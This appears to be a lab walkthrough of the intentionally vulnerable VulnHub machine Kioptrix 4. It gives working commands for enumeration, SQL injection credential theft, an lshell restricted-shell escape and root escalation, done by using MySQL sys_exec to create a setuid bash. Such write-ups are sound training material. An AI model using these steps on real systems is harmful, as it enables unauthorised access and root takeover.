# Kioptrix Level 1.3 (#4) (VulnHub) — Walkthrough

**Author:** Pratham Brahmbhatt · **Date:** 2 December 2026
**Target:** Kioptrix 4 — Ubuntu 8.04, Apache 2.2.8, PHP 5.2.4, Samba, OpenSSH 4.7p1
**Attacker:** Kali Linux 2026.2 · **Network:** VirtualBox NAT Network (isolated lab)

> Lab write-up for an intentionally vulnerable VM, done in my own isolated lab.

## Attack chain

1. Nmap finds SSH, HTTP and Samba.
2. The "LigGoat Secure Login" page is vulnerable to SQL injection, which gives user credentials.
3. SSH as `john` drops into a restricted shell (lshell).
4. lshell's `echo` passes input to Python's `os.system()`, so `/bin/bash` can be spawned.
5. MySQL runs as root with an empty root password and the `sys_exec` UDF loaded, which gives command execution as root.

## 1. Lab setup

| Host | IP | Role |
| --- | --- | --- |
| Kali | 192.168.2.5 | Attacker |
| Kioptrix 4 | 192.168.2.12 | Target |

## 2. Reconnaissance

```bash
nmap -sn 192.168.2.0/24
nmap -sV -p- 192.168.2.12
```

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | SSH | OpenSSH 4.7p1 Debian 8ubuntu1.2 |
| 80/tcp | HTTP | Apache 2.2.8 (Ubuntu), PHP 5.2.4 with Suhosin-Patch |
| 139, 445/tcp | SMB | Samba smbd 3.X–4.X (WORKGROUP) |

## 3. Web enumeration

```bash
curl http://192.168.2.12/        # "LigGoat Secure Login" form → checklogin.php
dirb http://192.168.2.12
```

`dirb` found `/images/` and `/john/` (both listable), plus `/member` and `/logout`.
User folders such as `/john/` and `/robert/` redirect to the login page.
They hint at valid usernames.

## 4. Initial access

The password field in `checklogin.php` is injectable. Logging in as `john` with a
classic SQL injection payload in the password field opens the member page, which shows john's password in clear text.

SSH needs legacy algorithms on modern clients:

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa -oPubkeyAcceptedAlgorithms=+ssh-rsa john@192.168.2.12
```

The login lands in **lshell** (LigGoat Shell). It allows only `cd clear echo exit help ll lpath ls`,
limits paths to `/home/john`, and kicks you out after forbidden paths.

### Escaping lshell

```
john:~$ echo os.system('/bin/bash')
```

Then fix the environment:

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export SHELL=/bin/bash
```

Common mistakes: a space before `(` breaks lshell's parser, and `'bin/bash/'`
(no leading slash, extra trailing slash) is not a valid path.

## 5. Privilege escalation

```bash
cat /var/www/checklogin.php          # DB creds: root with an empty password
ps aux | grep mysql                  # mysqld runs as root
ls /usr/lib/lib_mysqludf_sys.so      # sys_exec UDF available
```

Run OS commands as root through MySQL:

```bash
mysql -u root -e "select sys_exec('cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash');"
/tmp/rootbash -p
id
cat /root/congrats.txt
```

MySQL only listens on localhost, so this must be run from the SSH session, not from Kali.

## Issues hit and fixes

| Issue | Cause | Fix |
| --- | --- | --- |
| "no matching host key type found" | Server offers only ssh-rsa/ssh-dss | `-oHostKeyAlgorithms=+ssh-rsa` |
| "Bad key types '+ssh-dss'" | Modern OpenSSH removed DSA support | Use ssh-rsa instead |
| Kicked out of lshell | `cd ..` / `cd /home` are forbidden paths | Escape with `echo os.system('/bin/bash')` |
| Remote `mysql -h 192.168.2.12` hangs | MySQL bound to localhost | Run it inside the SSH session |

## Lessons learned

- Login forms on old PHP stacks are worth testing for SQL injection first.
- A "restricted shell" is only as strong as its weakest allowed command.
- Database services running as root, together with UDFs, give a direct route to root.
- Hard-coded database credentials in web code are a common pivot.
